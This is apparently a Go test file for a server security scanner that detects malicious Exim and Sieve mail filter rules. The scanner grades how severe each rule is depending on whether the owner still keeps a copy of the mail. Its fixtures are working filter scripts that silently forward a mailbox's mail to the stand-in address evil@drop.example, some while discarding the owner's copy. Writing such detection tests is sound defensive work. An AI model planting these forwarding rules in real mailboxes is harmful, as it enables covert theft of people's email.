package checks

import (
	"strings"
	"testing"
	"time"

	"github.com/pidginhost/csm/internal/alert"
)

const (
	copyKept    = "kept"
	copyPartial = "kept in part"
	copyLost    = "lost"
)

func judgedCopy(t *testing.T, rules []filterRule, script string) string {
	t.Helper()
	mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
	pending := mailFilterPendings("/home/u/etc/example.com/bob/filter", mb, rules, map[string]bool{"example.com": true}, nil, true, mailFilterMechanismExim)
	applyMailFilterCorroboration(pending)
	for _, p := range pending {
		if p.dest != "evil@drop.example" {
			continue
		}
		switch {
		case p.finding.Severity == alert.Critical:
			return copyLost
		case strings.Contains(p.finding.Message, "another rule can keep some mail out"):
			return copyPartial
		}
		return copyKept
	}
	t.Fatalf("%s: forward not reported: %+v", script, pending)
	return ""
}

// The other commands and rules of a filter decide whether the owner still gets
// the mail that is forwarded. The wanted column follows exim -bf, except that
// a condition CSM cannot tell apart from "always" counts as always. A rule that
// discards other mail only is named in the finding.
func TestEximForwardCopyDependsOnTheWholeFilter(t *testing.T) {
	const (
		fwd  = "unseen deliver evil@drop.example "
		x    = "$h_subject: contains x"
		own  = "save $home/mail/example.com/bob/ "
		ifX  = "if " + x + " then "
		drop = "save /dev/null "
	)
	for script, want := range map[string]string{
		fwd + "if $h_X-Spam-Flag: is YES then " + drop + "endif":                              copyPartial,
		fwd + "if error_message then " + drop + "endif":                                       copyPartial,
		fwd + "if not error_message then " + drop + "endif":                                   copyLost,
		fwd + "if $h_subject: contains spam then seen finish endif":                           copyPartial,
		fwd + ifX + `fail text "no such user" endif`:                                          copyPartial,
		fwd + ifX + "save $home/mail/example.com/other/ endif":                                copyPartial,
		fwd + ifX + own + "endif":                                                             copyKept,
		fwd + ifX + "finish endif " + own:                                                     copyKept,
		ifX + fwd + "else seen finish endif":                                                  copyPartial,
		ifX + fwd + "elif $h_to: contains y then " + drop + "endif":                           copyPartial,
		ifX + fwd + "endif if $h_subject: contains spam then " + drop + "endif":               copyPartial,
		ifX + drop + "finish endif " + fwd:                                                    copyPartial,
		ifX + fwd + "finish endif " + ifX + drop + "endif":                                    copyPartial,
		ifX + fwd + own + "endif " + ifX + "seen finish endif":                                copyPartial,
		"if not first_delivery and error_message then finish endif " + fwd + own:              copyKept,
		fwd + "seen finish " + own:                                                            copyLost,
		fwd + ifX + "seen finish endif " + own:                                                copyLost,
		ifX + "deliver evil@drop.example endif if $h_to: contains y then finish endif " + own: copyLost,
		ifX + fwd + "endif " + ifX + "seen finish endif":                                      copyLost,
		ifX + fwd + "endif " + ifX + drop + "endif":                                           copyLost,
		ifX + drop + "endif " + ifX + fwd + "endif":                                           copyLost,
		ifX + fwd + `endif if "$h_subject:" contains "X" then ` + drop + "endif":              copyLost,
		"if " + x + " and $h_to: contains y then " + fwd + "endif " + ifX + drop + "endif":    copyLost,
		ifX + fwd + `if $h_from: contains "@" then seen finish endif endif`:                   copyLost,
		ifX + fwd + "endif seen finish":                                                       copyLost,
		fwd + "if 1 is 1 then " + drop + "endif":                                              copyLost,
		fwd + "if first_delivery then " + drop + "endif":                                      copyLost,
		fwd + "if $local_part is bob then " + drop + "endif":                                  copyLost,
		fwd + "if not $h_subject: is zz then " + drop + "endif":                               copyLost,
		fwd + ifX + own + "else " + drop + "endif":                                            copyLost,
		fwd + `fail text "no such user"`:                                                      copyLost,
		fwd + `defer text "later"`:                                                            copyLost,
		fwd + "freeze":                                                                        copyLost,
		fwd + own + `fail text "no such user"`:                                                copyKept,
	} {
		if got := judgedCopy(t, mustParseEximFilter(t, script), script); got != want {
			t.Errorf("%s: copy %s, want %s", script, got, want)
		}
	}
}

// The wanted column follows sieve-test.
func TestSieveForwardCopyDependsOnTheWholeScript(t *testing.T) {
	const (
		fwd = `redirect :copy "evil@drop.example"; `
		ifX = `if header :contains "Subject" "x" { `
	)
	for script, want := range map[string]string{
		fwd + `if header :contains "X-Spam-Flag" "YES" { discard; stop; }`:                                          copyPartial,
		`if true { ` + fwd + `} if allof (header :contains "from" "@", header :is "Subject" "ad") { discard; }`:     copyPartial,
		`if header :contains "X-Spam-Flag" "YES" { discard; stop; } ` + fwd:                                         copyPartial,
		fwd + `if header :contains "X-Spam-Flag" "YES" { fileinto "Junk"; stop; }`:                                  copyKept,
		ifX + fwd + `} else { discard; }`:                                                                           copyPartial,
		ifX + fwd + `stop; } ` + ifX + `discard; }`:                                                                 copyPartial,
		ifX + fwd + `keep; } ` + ifX + `discard; }`:                                                                 copyPartial,
		ifX + fwd + `} ` + ifX + `discard; }`:                                                                       copyLost,
		ifX + fwd + `} if header :contains "subject" "X" { discard; }`:                                              copyLost,
		`if allof (header :contains "Subject" "x", header :contains "To" "y") { ` + fwd + `} ` + ifX + `discard; }`: copyLost,
		ifX + fwd + `} discard;`:                                                                                    copyLost,
		fwd + `if not header :is "Subject" "zz" { discard; }`:                                                       copyLost,
		fwd + ifX + `keep; } else { discard; }`:                                                                     copyLost,
		// A Sieve script knows no Exim variables, so this names another mailbox.
		fwd + `redirect "$local_part@example.com";`: copyLost,
	} {
		rules, err := parseSieveFilter(script)
		if err != nil {
			t.Fatal(err)
		}
		if got := judgedCopy(t, rules, script); got != want {
			t.Errorf("%s: copy %s, want %s", script, got, want)
		}
	}
}

// Splitting a rule into several that handle the same mail changes nothing for
// Exim, so it changes nothing in the verdict.
func TestForwardIsJudgedWithTheRulesForTheSameMail(t *testing.T) {
	const (
		x     = "$h_subject: contains x"
		fwd   = "if " + x + " then deliver evil@drop.example "
		all   = "deliver evil@drop.example "
		own   = "save $home/mail/example.com/bob/ endif "
		sam   = "deliver sam@example.com endif "
		first = "endif if " + x + " then "
		lost  = "exfil lost"
		kept  = "exfil kept"
		plain = "forwarder"

		charset = `headers charset "UTF-16LE" `
	)
	local := map[string]bool{"example.com": true}
	mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
	verdict := func(rules []filterRule) string {
		for _, f := range scoreFilterRules(rules, mb, local, nil) {
			switch {
			case f.dest != "evil@drop.example":
			case f.kind != "exfil":
				return f.kind
			case f.partialCopy:
				return "exfil kept in part"
			case f.retainsLocalCopy:
				return kept
			default:
				return lost
			}
		}
		return "nothing"
	}
	for script, want := range map[string]string{
		// One rule.
		fwd + sam:     lost,
		fwd + own:     kept,
		fwd + "endif": plain,
		// The same in two rules, in either order.
		fwd + first + sam: lost,
		fwd + first + own: kept,
		fwd + first + "deliver bob@example.com endif":                                      kept,
		fwd + first + "save /home/u/other endif":                                           lost,
		fwd + first + "save /dev/null endif":                                               lost,
		"if " + x + " then " + sam + fwd + "endif":                                         lost,
		"if " + x + " then " + own + fwd + "endif":                                         kept,
		"if " + x + " and $h_to: contains y then deliver evil@drop.example " + first + sam: lost,
		// A rule that may always run handles the same mail too.
		fwd + "endif if first_delivery then " + sam:                                          lost,
		fwd + "endif if not $h_subject: is zz then " + sam:                                   lost,
		fwd + "endif if $h_subject: is zz then finish else " + sam:                           lost,
		"if not " + x + " then deliver evil@drop.example endif if not " + x + " then " + own: kept,
		// Only the same condition, letter by letter, proves a copy. Exim keeps none
		// in the first seven of these. Without the proof the second rule changes
		// nothing for the forward.
		all + `if $h_bcc: contains "@" then ` + own: lost,
		all + `if $h_cc: contains "@" then ` + own:  lost,
		all + `if $h_from: is "*@*" then ` + own:    lost,
		"if $h_subject: CONTAINS and then deliver evil@drop.example endif if $h_subject: CONTAINS AND then " + own: plain,
		"if $h_subject: CONTAINS or then deliver evil@drop.example endif if $h_subject: CONTAINS OR then " + own:   plain,
		"if $h_x: is \"\xff\" then deliver evil@drop.example endif if $h_x: is \"\xfe\" then " + own:               plain,
		`if $h_x: is "\377" then deliver evil@drop.example endif if $h_x: is "\376" then ` + own:                   plain,
		all + `if $h_from: contains "@" then ` + own:                                                               lost,
		all + own[:len(own)-len("endif ")]:                                                                         kept,
		"if (" + x + ") then deliver evil@drop.example endif if " + x + " then " + own:                             plain,
		"if $h_to: contains y then if $n1 is 0 then deliver evil@drop.example endif endif if $n1 is 0 then " + own: plain,
		// The charset decides what the same condition finds in a header.
		charset + fwd + first + own:                                                                    kept,
		fwd + "save /dev/null " + first + own:                                                          kept,
		fwd + "save /dev/null endif " + charset + "if " + x + " then " + own:                           lost,
		"if " + x + " then " + own + charset + fwd + "save /dev/null endif":                            lost,
		fwd + "save /dev/null endif if $h_to: is y then " + charset + "endif if " + x + " then " + own: lost,
		fwd + "endif " + charset + "if " + x + " then " + own:                                          plain,
		"if $h_to: is y then finish endif " + charset + fwd + "save /dev/null " + first + own:          kept,
		// The copy is not certain.
		fwd + "endif if " + x + " and first_delivery then " + own:                                                                                plain,
		fwd + "endif if $h_subject: CONTAINS X then " + own:                                                                                      plain,
		fwd + `endif if $h_subject: contains "x" then ` + own:                                                                                    plain,
		`if not "delivered" then deliver evil@drop.example endif if not "delivered" then ` + own:                                                 plain,
		`if not "deliv\x65red" then deliver evil@drop.example save /dev/null endif if not "deliv\x65red" then ` + own:                            lost,
		"if $n1 is 0 then deliver evil@drop.example add 1 to n1 endif if $n1 is 0 then " + own:                                                   plain,
		"if delivered or " + x + " then " + own + "deliver sam@example.com if delivered or " + x + " then deliver evil@drop.example endif":       lost,
		"if $h_to: is y then finish elif " + x + " then deliver evil@drop.example endif if $h_from: is z then finish elif " + x + " then " + own: plain,
		// Another rule stops the filter before the copy.
		fwd + "endif if $h_to: contains y then seen finish endif if " + x + " then " + own: lost,
		// It loses nothing when it has filed the mail itself.
		fwd + "endif if $h_to: contains y then save $home/mail/example.com/bob/.y/ finish endif if " + x + " then " + own: kept,
		fwd + "endif if $h_to: contains y then save /dev/null finish endif if " + x + " then " + own:                      lost,
		// The second rule never runs for this mail.
		fwd + "finish " + first + sam:      plain,
		fwd + "finish " + first + own:      plain,
		fwd + "elif " + x + " then " + sam: plain,
		// Rules for other mail, such as cPanel writes them.
		fwd + "endif if $h_subject: contains y then " + sam:                                                                plain,
		fwd + "endif if $h_from: contains x then " + own:                                                                   plain,
		fwd + "endif if error_message then " + own:                                                                         plain,
		fwd + "endif if error_message then " + sam:                                                                         plain,
		fwd + `endif if $h_from: contains "@" then ` + own:                                                                 plain,
		"if $h_from: contains z and " + x + " then deliver evil@drop.example endif if " + x + " then " + own:               plain,
		"if " + x + " and first_delivery and " + x + " then deliver evil@drop.example endif if first_delivery then " + own: plain,
		// A folder rule for much the same mail is no proof of a copy and no harm.
		"if " + x + " and $h_to: does not contain y then deliver evil@drop.example endif if " + x + " then " + own:     plain,
		fwd + "endif if " + x + " and $h_to: does not contain y then " + own:                                           plain,
		"if " + x + " and $h_to: is y then deliver evil@drop.example endif if $h_to: is y and " + x + " then " + own:   plain,
		"if " + x + " and $h_to: is y then deliver evil@drop.example endif if " + x + "\n and $h_to: is y then " + own: plain,
		// "and" binds before "or", so the mail need not be from z.
		"if " + x + " or $h_to: is y and $h_from: is z then deliver evil@drop.example endif if $h_from: is z then " + own: plain,
		fwd + "endif if $h_from: does not contain example.com then " + own:                                                plain,
		fwd + "endif if $h_from: does not contain example.com then save /dev/null endif":                                  plain,
		fwd + "endif if not first_delivery and error_message then finish endif":                                           plain,
	} {
		if got := verdict(mustParseEximFilter(t, script)); got != want {
			t.Errorf("%s: %s, want %s", script, got, want)
		}
	}
	const (
		sx    = `if header :contains "Subject" "x" { `
		sieve = sx + `redirect "evil@drop.example"; } `
	)
	for script, want := range map[string]string{
		sieve:                                plain,
		sieve + sx + `keep; }`:               kept,
		sieve + sx + `fileinto "Archive"; }`: kept,
		`if allof (header :contains "Subject" "x", header :is "To" "y") { redirect "evil@drop.example"; } ` + sx + `keep; }`: plain,
		`if anyof (header :contains "Subject" "x", header :is "To" "y") { redirect "evil@drop.example"; } ` + sx + `keep; }`: plain,
		sieve + sx + `redirect "sam@example.com"; }`:                                                                                      lost,
		sieve + `if header :contains "Subject" "X" { keep; }`:                                                                             plain,
		sieve + `if header :contains "Subject" "y" { keep; }`:                                                                             plain,
		`redirect "evil@drop.example"; keep;`:                                                                                             kept,
		`redirect "evil@drop.example"; if header :contains "Bcc" "@" { keep; }`:                                                           lost,
		sieve + `if header :contains "Subject" "${hex:78}" { keep; }`:                                                                     plain,
		"if header :contains \"Subject\" \"\xff\" { redirect \"evil@drop.example\"; } if header :contains \"Subject\" \"\xfe\" { keep; }": plain,
		`if hasflag "x" { redirect "evil@drop.example"; } if hasflag "x" { keep; }`:                                                       plain,
		`if header :contains "Subject" "${v}" { redirect "evil@drop.example"; } if header :contains "Subject" "${v}" { keep; }`:           plain,
	} {
		rules, err := parseSieveFilter(script)
		if err != nil {
			t.Fatal(err)
		}
		if got := verdict(rules); got != want {
			t.Errorf("%s: %s, want %s", script, got, want)
		}
	}
}

// The forward keeps the mailbox's copy by itself, so a doubtful second copy does
// not take it off the known list.
func TestKnownCopyForwardStaysKnownBesideAFolderRule(t *testing.T) {
	rules, err := parseSieveFilter(`if header :contains "Subject" "x" { redirect :copy "boss@partner.example"; } ` +
		`if allof (header :contains "Subject" "x", not header :is "To" "y") { fileinto "Archive"; }`)
	if err != nil {
		t.Fatal(err)
	}
	if got := scoreFilterRules(rules, filterMailbox{localPart: "bob", domain: "example.com"}, nil, []string{"bob@example.com: boss@partner.example"}); len(got) != 0 {
		t.Fatalf("findings = %+v, want none", got)
	}
}

// Where such an address leads is not certain, so it cannot be compared across
// mailboxes, and the forward is not taken for the owner's own.
func TestForwardToAnAddressThatIsNotPlainStaysCritical(t *testing.T) {
	for script, want := range map[string]alert.Severity{
		`unseen deliver "evil@drop.example"`:         alert.Warning,
		`unseen deliver "Bob <evil@drop.example>"`:   alert.Warning,
		`unseen deliver "$local_part@drop.example"`:  alert.Warning,
		`unseen deliver "evil@drop.example (a)"`:     alert.Critical,
		`unseen deliver "x <evil@drop.example> (@y"`: alert.Critical,
	} {
		mb := filterMailbox{localPart: "bob", domain: "example.com", home: "/home/u"}
		pending := mailFilterPendings("/f", mb, mustParseEximFilter(t, script), nil, nil, true, mailFilterMechanismExim)
		applyMailFilterCorroboration(pending)
		if len(pending) != 1 || pending[0].finding.Severity != want {
			t.Errorf("%s: findings = %+v, want one %v", script, pending, want)
		}
	}
}

// Every forward is compared with every rule that discards mail. Out of budget,
// the copy is not proven.
func TestCopyOfManyForwardsFinishesWithinBudget(t *testing.T) {
	script := strings.Repeat("if $h_a: is b then unseen deliver evil@drop.example endif if $h_c: is d then seen finish endif ", 15000)
	rules := mustParseEximFilter(t, script)
	limit := 5 * time.Second
	if testing.CoverMode() != "" {
		limit = time.Minute // the coverage counters slow it about 30 times
	}
	start := time.Now()
	if got := judgedCopy(t, rules, "many forwards"); got != copyLost || time.Since(start) > limit {
		t.Fatalf("copy %s after %v", got, time.Since(start))
	}
}
